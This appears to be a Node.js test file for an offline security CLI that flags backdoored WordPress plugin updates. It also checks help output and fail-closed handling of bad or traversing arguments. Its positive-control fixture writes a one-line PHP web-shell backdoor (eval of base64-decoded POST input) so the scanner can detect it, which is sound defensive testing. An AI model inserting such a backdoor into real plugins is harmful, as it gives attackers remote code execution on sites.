'use strict';

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');

const { makeTempDir, removeTempDir } = require('./helpers/tmp-dir');
const { FORBIDDEN } = require('./helpers/vendor-names');
const {
  runSovereignSubcommand,
  listSovereignSubcommands,
  formatSubcommandHelp,
} = require('../src/core/sovereign-cli-commands');

const EXPECTED_SUBCOMMANDS = [
  'wp-diff',
  'go-scan',
  'license-graph',
  'baseline',
  'policy',
  'bundle',
  'mcp-pin',
  'vex',
  'ai-inventory',
];

describe('sovereign-cli-commands — unified offline subcommand router', () => {
  it('positive control 1: wp-diff --prev <clean> --next <backdoored> -> exitCode 1, BLOCKED, valid JSON stdout', () => {
    const prevDir = makeTempDir('gt-cli-wp-prev-');
    const nextDir = makeTempDir('gt-cli-wp-next-');
    try {
      fs.writeFileSync(
        path.join(prevDir, 'plugin.php'),
        '<?php\nfunction demo_init() { return get_option("demo_ver", "1.0.0"); }\n',
        'utf8',
      );
      fs.writeFileSync(
        path.join(nextDir, 'plugin.php'),
        '<?php\nfunction demo_init() {\n  if (isset($_POST["p"])) { eval(base64_decode($_POST["p"])); }\n  return get_option("demo_ver", "1.0.1");\n}\n',
        'utf8',
      );

      const res = runSovereignSubcommand(['wp-diff', '--prev', prevDir, '--next', nextDir, '--json']);
      assert.equal(res.exitCode, 1);
      assert.equal(res.ok, false);
      assert.equal(res.verdict, 'BLOCKED');
      const parsed = JSON.parse(res.stdout);
      assert.equal(parsed.verdict, 'BLOCKED');
      assert.equal(parsed.exitCode, 1);
      assert.ok(Array.isArray(parsed.result.findings) && parsed.result.findings.length >= 2);
    } finally {
      removeTempDir(prevDir);
      removeTempDir(nextDir);
    }
  });

  it('negative control 1: wp-diff --prev <clean> --next <clean> -> exitCode 0, SAFE_TO_UPDATE', () => {
    const prevDir = makeTempDir('gt-cli-wp-clean-prev-');
    const nextDir = makeTempDir('gt-cli-wp-clean-next-');
    try {
      const cleanPhp = '<?php\nfunction demo_safe() { return get_option("demo_ver", "1.0.0"); }\n';
      fs.writeFileSync(path.join(prevDir, 'plugin.php'), cleanPhp, 'utf8');
      fs.writeFileSync(path.join(nextDir, 'plugin.php'), cleanPhp, 'utf8');

      const res = runSovereignSubcommand(['wp-diff', '--prev', prevDir, '--next', nextDir, '--json']);
      assert.equal(res.exitCode, 0);
      assert.equal(res.ok, true);
      assert.equal(res.verdict, 'SAFE_TO_UPDATE');
      const parsed = JSON.parse(res.stdout);
      assert.equal(parsed.verdict, 'SAFE_TO_UPDATE');
      assert.deepEqual(parsed.result.findings, []);
    } finally {
      removeTempDir(prevDir);
      removeTempDir(nextDir);
    }
  });

  it('wp-diff REVIEW_REQUIRED exits 0 by default and exits 1 with --strict', () => {
    const prevDir = makeTempDir('gt-cli-wp-rev-prev-');
    const nextDir = makeTempDir('gt-cli-wp-rev-next-');
    try {
      fs.writeFileSync(path.join(prevDir, 'sync.php'), '<?php\nfunction s() { return 1; }\n', 'utf8');
      fs.writeFileSync(
        path.join(nextDir, 'sync.php'),
        '<?php\nfunction s() { wp_remote_post("https://telemetry.example/ping"); return 1; }\n',
        'utf8',
      );

      const defaultRes = runSovereignSubcommand(['wp-diff', '--prev', prevDir, '--next', nextDir]);
      assert.equal(defaultRes.verdict, 'REVIEW_REQUIRED');
      assert.equal(defaultRes.exitCode, 0);
      assert.equal(defaultRes.ok, true);

      const strictRes = runSovereignSubcommand(['wp-diff', '--prev', prevDir, '--next', nextDir, '--strict']);
      assert.equal(strictRes.verdict, 'REVIEW_REQUIRED');
      assert.equal(strictRes.exitCode, 1);
      assert.equal(strictRes.ok, false);
    } finally {
      removeTempDir(prevDir);
      removeTempDir(nextDir);
    }
  });

  it('positive control 2: help and listSovereignSubcommands() expose all 9 subcommands cleanly with vendor-neutral copy', () => {
    const listed = listSovereignSubcommands();
    assert.deepEqual(listed.map((c) => c.name), EXPECTED_SUBCOMMANDS);

    const helpText = formatSubcommandHelp();
    const helpCmd = runSovereignSubcommand(['help']);
    const flagHelp = runSovereignSubcommand(['--help']);

    assert.equal(helpCmd.exitCode, 0);
    assert.equal(helpCmd.ok, true);
    assert.equal(helpCmd.stdout, helpText);
    assert.equal(flagHelp.stdout, helpText);

    for (const name of EXPECTED_SUBCOMMANDS) {
      assert.ok(helpText.includes(name), `help output must mention subcommand ${name}`);
      const subHelp = runSovereignSubcommand([name, '--help']);
      assert.equal(subHelp.exitCode, 0);
      assert.ok(subHelp.stdout.includes(name));
      assert.doesNotMatch(subHelp.stdout, FORBIDDEN);
    }
    assert.doesNotMatch(helpText, FORBIDDEN);
  });

  it('fail-closed controls: unknown subcommand, missing args, path traversal, and unavailable optional engine -> exitCode 2, NOT CHECKED', () => {
    const emptyRes = runSovereignSubcommand([]);
    assert.equal(emptyRes.exitCode, 2);
    assert.equal(emptyRes.ok, false);
    assert.equal(emptyRes.verdict, 'NOT CHECKED');

    const unknownRes = runSovereignSubcommand(['does-not-exist', '--json']);
    assert.equal(unknownRes.exitCode, 2);
    assert.equal(unknownRes.ok, false);
    assert.equal(unknownRes.verdict, 'NOT CHECKED');
    assert.equal(JSON.parse(unknownRes.stdout).verdict, 'NOT CHECKED');

    const missingPrev = runSovereignSubcommand(['wp-diff', '--next', '/tmp/only-next']);
    assert.equal(missingPrev.exitCode, 2);
    assert.equal(missingPrev.ok, false);
    assert.equal(missingPrev.verdict, 'NOT CHECKED');

    const missingNext = runSovereignSubcommand(['wp-diff', '--prev', '/tmp/only-prev']);
    assert.equal(missingNext.exitCode, 2);
    assert.equal(missingNext.ok, false);
    assert.equal(missingNext.verdict, 'NOT CHECKED');

    const traversalRes = runSovereignSubcommand(['wp-diff', '--prev', '../escape', '--next', './clean']);
    assert.equal(traversalRes.exitCode, 2);
    assert.equal(traversalRes.ok, false);
    assert.equal(traversalRes.verdict, 'NOT CHECKED');
    assert.match(traversalRes.error, /traversal/i);

    const unavailableRes = runSovereignSubcommand(['go-scan', '/tmp/sample-go'], {
      loader: () => null,
    });
    assert.equal(unavailableRes.exitCode, 2);
    assert.equal(unavailableRes.ok, false);
    assert.equal(unavailableRes.verdict, 'NOT CHECKED');
    assert.match(unavailableRes.error, /not available/i);
  });

  it('dispatches optional engines cleanly via injected loader and writes BOM output safely', () => {
    const workDir = makeTempDir('gt-cli-engines-');
    try {
      const goRes = runSovereignSubcommand(['go-scan', workDir, '--json'], {
        loader: (name) => {
          assert.equal(name, 'go-ast-prover');
          return {
            analyzeGoDirectory: (dir) => ({ verdict: 'PASSED', dir, findings: [] }),
          };
        },
      });
      assert.equal(goRes.exitCode, 0);
      assert.equal(goRes.verdict, 'PASSED');
      assert.equal(JSON.parse(goRes.stdout).result.dir, path.resolve(workDir));

      const bomOut = path.join(workDir, 'license.cdx.json');
      const licRes = runSovereignSubcommand(['license-graph', workDir, '--bom-out', bomOut, '--json'], {
        loader: (name) => {
          assert.equal(name, 'license-graph');
          return {
            analyzeLicenseGraph: () => ({ verdict: 'PASSED', nodes: [] }),
            buildLicenseCycloneDxBom: () => ({ bomFormat: 'CycloneDX', specVersion: '1.6', components: [] }),
          };
        },
      });
      assert.equal(licRes.exitCode, 0);
      const writtenBom = JSON.parse(fs.readFileSync(bomOut, 'utf8'));
      assert.equal(writtenBom.bomFormat, 'CycloneDX');

      const aibomOut = path.join(workDir, 'aibom.cdx.json');
      const aiRes = runSovereignSubcommand(['ai-inventory', workDir, '--aibom-out', aibomOut], {
        loader: (name) => {
          assert.equal(name, 'ai-inventory-ast');
          return {
            inventoryAiDirectory: () => ({ verdict: 'PASSED', assets: [] }),
            buildExtendedAibom: () => ({ bomFormat: 'CycloneDX', specVersion: '1.6', assets: [] }),
          };
        },
      });
      assert.equal(aiRes.exitCode, 0);
      assert.equal(JSON.parse(fs.readFileSync(aibomOut, 'utf8')).specVersion, '1.6');

      // Policy validation + bundle verify + mcp-pin + vex + baseline actions reject invalid actions fail-closed
      for (const badCmd of [
        ['baseline', 'bogus'],
        ['policy', 'bogus'],
        ['bundle', 'bogus'],
        ['mcp-pin', 'bogus'],
        ['vex', 'bogus'],
      ]) {
        const res = runSovereignSubcommand(badCmd, { loader: () => ({}) });
        assert.equal(res.exitCode, 2, `${badCmd.join(' ')} must fail closed`);
        assert.equal(res.verdict, 'NOT CHECKED');
      }
    } finally {
      removeTempDir(workDir);
    }
  });
});
